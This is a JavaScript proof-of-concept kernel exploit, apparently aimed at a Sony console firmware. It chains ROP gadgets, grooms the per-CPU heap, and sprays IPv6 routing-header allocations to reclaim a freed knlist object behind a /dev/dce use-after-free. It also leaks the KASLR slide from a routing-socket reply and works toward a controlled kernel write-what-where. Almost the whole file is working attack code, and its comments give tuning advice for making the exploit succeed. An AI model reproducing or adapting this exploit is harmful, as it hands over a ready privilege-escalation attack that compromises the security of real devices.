// F7 STAGE-9: PLANT-RACE + allocbucket-aware reclaim vs Sony's RANDOMIZED per-CPU magazine (two agents,
// byte-identical 14.22 disasm). The per-CPU 256 cache has a LIFO allocbucket (cap 61, served first) and a
// RANDOM-index magazine (cap 15 / watermark 11, free target). Deterministic reclaim is impossible; best is
// statistical. Stage-8 missed because N_SPRAY=96 > allocbucket cap 61 -> LIFO overflowed -> the magazine
// flushed O to the keg DEPOT, out of per-CPU reach. FIX: N_SPRAY = 61 exactly.
//   Phase A (61 set): first alloc imports ONE 61-item bucket into the LIFO, the 61 allocs drain it to 0.
//     O (freed to the magazine by close) is untouched (allocs prefer the LIFO).
//   Phase B (61 clear): 61 frees refill the magazine; on each hit of cap 15 it RANDOM-drains 4 into the LIFO.
//     LIFO ends ~46-50 (< 61, NO depot flush). O leaves the magazine for the LIFO with P~0.97 over ~11 drains.
//   Phase C (61 set): 61 allocs pop the LIFO deterministically (LIFO non-empty) -> O captured into a resident
//     forged RTHDR chunk; trailing allocs serve the magazine (1/count) to catch the O-stayed-in-magazine case.
//     Ends all-resident, never cleared -> O holds our forged knlist when main fires.
// Then main fires EV_DELETE on the planted survivor -> knote_drop -> knlist_remove -> kl_lock(arm) -> *T=MARKER.
// Reclaim is probabilistic AND composes with the ~40% plant-race win, so BANK MANY RUNS. Attribution: userland
// T, read back in JS (no kernel read). VERDICT WRITE CONFIRMED iff T==MARKER. Build-time asserts throw
// STAGE_STOP (safe) on layout drift. Never reopen /dev/dce. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_CLOSE = 0x6, SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_SETSOCKOPT = 0x69;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const SYS_THR_NEW = 0x1c7, SYS_THR_EXIT = 0x1af, SYS_CPUSET_SETAFFINITY = 0x1e8;
const AF_ROUTE = 17, SOCK_RAW_L = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40, RTM_HDR = 0x98, SO_USELOOPBACK = 0x40, MSG_DONTWAIT = 0x80;
const AF_INET6_ = 28, SOCK_DGRAM_ = 2, LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, EV_DELETE = 0x0002, SEL = 6;
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1, CPUSET_SIZE = 0x10, MAIN_CORE = 4, CHILD_CORE = 5;
const N_KEYS = 24, N_SPRAY = 61, CHILD_DONE = 0xd0c3;   // N_SPRAY=61 = 256-zone allocbucket cap (no depot flush)
// --- per-boot KASLR (VERIFIED vs F12 each run; update only on reboot) ---
const SLIDE = 0x4f960000n;
const WRITE_STUB = 0xffffffff804699e0n + SLIDE;   // CFI-valid jump-thunk -> write gadget 0x806377a0 (idx 0x710)
const MARKER = 0x00212144454e5750n;               // "PWNED!!\0" little-endian
const GUARD_UNSLID = 0xffffffff83b5c310n;         // &__stack_chk_guard (F12 anchor)
// AF_INET6, SOCK_DGRAM, SOL_SOCKET, O_RDWR from core.js.

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const target = malloc(16); write64(target + 0, 0n); write64(target + 8, 0n);
  const T_TARGET = BigInt(target);
  const arm = malloc(0x98);
  for (let i = 0; i < 0x98; i += 8) write64(arm + i, 0n);
  write64(arm + 0x00, T_TARGET - 0x10n);
  write64(arm + 0x18, BigInt(arm));
  write64(arm + 0x88, MARKER);

  const kadd = [], kdel = [];
  for (let k = 0; k < N_KEYS; k++) {
    const ident = (BigInt(SEL) << 48n) | BigInt(k + 1);
    const a = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(a + i, 0n);
    write64(a + 0x00, ident); write16(a + 0x08, DCE_FILTER); write16(a + 0x0a, EV_ADD);
    const d = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(d + i, 0n);
    write64(d + 0x00, ident); write16(d + 0x08, DCE_FILTER); write16(d + 0x0a, EV_DELETE);
    kadd.push(a); kdel.push(d);
  }

  const sbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(sbuf + i, 0n);
  write8(sbuf + 1, 0x12); write8(sbuf + 3, 9);
  write64(sbuf + 0x30, 0n);
  write64(sbuf + 0x38, WRITE_STUB);
  write64(sbuf + 0x40, WRITE_STUB);
  write64(sbuf + 0x58, BigInt(arm));
  write32(sbuf + 0x60, 0);

  const d0 = RTM_HDR, g = d0 + 0x10, au = g + 0x100, msglen = au + 0x100;
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen); write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); write32(msg + 0x14, 0x13371337);
  write8(msg + d0, 0x10); write8(msg + d0 + 1, 2); write32(msg + d0 + 4, 0x0100007f);
  write8(msg + g, 0xff); write8(msg + au, 0xff); write8(msg + au + 1, 28);
  const reply = malloc(0x800);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts, 0n); write64(ts + 8, 2000000n);
  const tsw = malloc(0x10); write64(tsw, 0n); write64(tsw + 8, 50000000n);    // 50ms: child does 61x (socket+3 setsockopt)

  // ---- child ROP buffer ----
  const child_rop = malloc(0xc800), child_stack = malloc(0x100), child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0n);
  const cmark = malloc(8); write64(cmark, 0n);
  const child_mask = malloc(CPUSET_SIZE); write64(child_mask, 0n); write64(child_mask + 8, 0n);
  write8(child_mask + (CHILD_CORE >> 3), 1 << (CHILD_CORE & 7));
  const main_mask = malloc(CPUSET_SIZE); write64(main_mask, 0n); write64(main_mask + 8, 0n);
  write8(main_mask + (MAIN_CORE >> 3), 1 << (MAIN_CORE & 7));
  const thr_param = malloc(0x68); for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0n);

  // phase layout (bytes from child_rop): pin(104) close(40) A(61*248) B(61*104) C(61*104) mark(40) exit(40)
  const PIN = 104, CLOSE = 40, A_ENT = 248, BC_ENT = 104;
  const baseA = child_rop + PIN + CLOSE;
  const baseB = baseA + N_SPRAY * A_ENT;
  const baseC = baseB + N_SPRAY * BC_ENT;

  let p = child_rop; const emit = (v) => { write64(p, v); p += 8; };
  const close_fd_slot = [];
  // pin core5
  emit(t.pop_rax); emit(SYS_CPUSET_SETAFFINITY); emit(t.pop_rdi); emit(CPU_LEVEL_WHICH);
  emit(t.pop_rsi); emit(CPU_WHICH_TID); emit(t.pop_rdx); emit(-1); emit(t.pop_rcx); emit(CPUSET_SIZE);
  emit(t.pop_r8); emit(child_mask); emit(t.syscall_wrapper);
  if (p !== child_rop + PIN) throw new Error('LAYOUT_PIN|' + (p - child_rop));
  // close(dce) [free O] — rdi patched by main open store_abs
  emit(t.pop_rax); emit(SYS_CLOSE); emit(t.pop_rdi); close_fd_slot.push(p); emit(0); emit(t.syscall_wrapper);
  if (p !== baseA) throw new Error('LAYOUT_A|' + (p - child_rop));
  // phase A: socket + 3 fd-stores (A-set, B-clear, C-set) + setsockopt(set RTHDR)
  for (let i = 0; i < N_SPRAY; i++) {
    const eA = p;
    const aSetImm = eA + 168, bClrImm = baseB + i * BC_ENT + 24, cSetImm = baseC + i * BC_ENT + 24;
    emit(t.pop_rax); emit(SYS_SOCKET); emit(t.pop_rdi); emit(AF_INET6_); emit(t.pop_rsi); emit(SOCK_DGRAM_); emit(t.pop_rdx); emit(0); emit(t.syscall_wrapper);
    emit(t.pop_rdi); emit(aSetImm); emit(t.store_rax);
    emit(t.pop_rdi); emit(bClrImm); emit(t.store_rax);
    emit(t.pop_rdi); emit(cSetImm); emit(t.store_rax);
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(sbuf); emit(t.pop_r8); emit(152); emit(t.syscall_wrapper);
    if (p !== eA + A_ENT) throw new Error('LAYOUT_AENT|' + i + '|' + (p - eA));
  }
  if (p !== baseB) throw new Error('LAYOUT_B|' + (p - child_rop));
  // phase B: clear RTHDR (free) on each socket — rdi patched by A's store, optval NULL optlen 0
  for (let i = 0; i < N_SPRAY; i++) {
    const eB = p;
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(0); emit(t.pop_r8); emit(0); emit(t.syscall_wrapper);
    if (p !== eB + BC_ENT) throw new Error('LAYOUT_BENT|' + i);
  }
  if (p !== baseC) throw new Error('LAYOUT_C|' + (p - child_rop));
  // phase C: re-set RTHDR (pop LIFO -> reclaim O, resident) — rdi patched by A's store
  for (let i = 0; i < N_SPRAY; i++) {
    const eC = p;
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(sbuf); emit(t.pop_r8); emit(152); emit(t.syscall_wrapper);
    if (p !== eC + BC_ENT) throw new Error('LAYOUT_CENT|' + i);
  }
  // mark done + thr_exit
  emit(t.pop_rdi); emit(cmark); emit(t.pop_rax); emit(CHILD_DONE); emit(t.store_rax);
  emit(t.pop_rax); emit(SYS_THR_EXIT); emit(t.pop_rdi); emit(0); emit(t.syscall_wrapper);
  if (p - child_rop > 0xc800) throw new Error('CHILD_ROP_OVERFLOW|' + (p - child_rop));

  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp); write64(thr_param + 0x10, child_stack);
  write64(thr_param + 0x18, 0xf0); write64(thr_param + 0x20, child_tls); write64(thr_param + 0x28, 0x100);

  // ---- main call sequence ----
  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };

  const fsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const fopt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const fwr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const fnap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const frd = poc_syscall(SYS_RECVFROM, [0, reply, 0x800, MSG_DONTWAIT, 0, 0]);
  fsock.forward = [{ to: fopt, arg: 0 }, { to: fwr, arg: 0 }, { to: frd, arg: 0 }];
  re(fsock); re(fopt); re(fwr); re(fnap); const s_frd = re(frd);

  re(poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, main_mask]));

  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]); op.store_abs = close_fd_slot;
  const kq = poc_syscall(SYS_KQUEUE, []);
  const spawn = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);
  const s_op = re(op); const s_kq = re(kq); const s_spawn = re(spawn);

  const kqfwd = [];
  let s_race0 = 0;
  for (let k = 0; k < N_KEYS; k++) { const c = poc_syscall(SYS_KEVENT, [0, kadd[k], 1, 0, 0, 0]); kqfwd.push({ to: c, arg: 0 }); const s = re(c); if (k === 0) s_race0 = s; }

  re(poc_syscall(SYS_NANOSLEEP, [tsw, 0]));

  let s_fire0 = 0;
  for (let k = 0; k < N_KEYS; k++) { const c = poc_syscall(SYS_KEVENT, [0, kdel[k], 1, 0, 0, 0]); kqfwd.push({ to: c, arg: 0 }); const s = re(c); if (k === 0) s_fire0 = s; }
  kq.forward = kqfwd;

  st = {
    backing, cmark_off: cmark - backing, reply_off: reply - backing, target_off: target - backing, T: T_TARGET,
    frd: s_frd, op: s_op, kq: s_kq, spawn: s_spawn, race0: s_race0, fire0: s_fire0,
  };
  return seq;
}

function poc_main() {
  if (!st) { beacon('F7S9', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const q = (off) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(stage_view.getUint8(off + k)); return v; };
  const cmk = stage_view.getUint32(st.cmark_off, true) >>> 0;

  const b = new Uint8Array(0x800);
  for (let i = 0; i < 0x800; i++) b[i] = stage_view.getUint8(st.reply_off + i);
  let author = -1;
  for (let i = RTM_HDR; i + 1 < 0x800; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  let slideOK = '?', stale = false;
  if (author >= 0) {
    let r15 = 0n; for (let k = 7; k >= 0; k--) r15 = (r15 << 8n) | BigInt(b[author + 0xa8 + k] | 0);
    const leaked = r15 - GUARD_UNSLID;
    stale = leaked !== SLIDE;
    slideOK = stale ? `MISMATCH leaked=0x${leaked.toString(16)} -> DO NOT TRUST` : `OK(0x${SLIDE.toString(16)})`;
  }
  const tgt = q(st.target_off);
  let addHits = 0; for (let k = 0; k < N_KEYS; k++) if (slot(st.race0 + k) === 0) addHits++;
  let fireHits = 0; for (let k = 0; k < N_KEYS; k++) if (slot(st.fire0 + k) === 0) fireHits++;
  beacon('F7S9', `open=${slot(st.op)} kq=${slot(st.kq)} thr_new=${slot(st.spawn)} child_done=${cmk === CHILD_DONE ? 1 : 0} slide=${slideOK}`);
  flush_beacons();
  beacon('F7S9', `EV_ADD_ok=${addHits}/${N_KEYS} EV_DELETE_ok(fired)=${fireHits}/${N_KEYS} N_SPRAY=${N_SPRAY} target_post=0x${tgt.toString(16)} T=0x${st.T.toString(16)}`);
  flush_beacons();

  let v;
  if (stale) v = 'SLIDE stale (reboot?) — forged VAs invalid; update SLIDE. Did NOT trust this run.';
  else if (tgt === MARKER) v = `WRITE CONFIRMED (PLANT-RACE + allocbucket-aware reclaim): userland T got MARKER via the kernel gadget. dce dangling-knlist UAF => controlled write-what-where on 14.00 despite the randomized magazine. fireHits=${fireHits}. Retarget T to a kernel VA; linchpin dissolved.`;
  else if (fireHits > 0) v = `survivor fired (${fireHits}) but T unchanged (0x${tgt.toString(16)}); child_done=${cmk === CHILD_DONE ? 1 : 0}. Reclaim still missed O this run — random magazine. RE-RUN (reclaim is probabilistic, ~1/3+ per run; composes with the plant). If many runs miss, add magazine-only capture allocs after phase C. No crash = safe.`;
  else v = `no survivor (EV_DELETE_ok=0; EV_ADD_ok=${addHits}, child_done=${cmk === CHILD_DONE ? 1 : 0}). Plant window not hit — re-run (survivors appear when EV_ADD_ok<${N_KEYS}). No crash = safe.`;
  beacon('F7S9', `VERDICT ${v}`);
  flush_beacons();
}
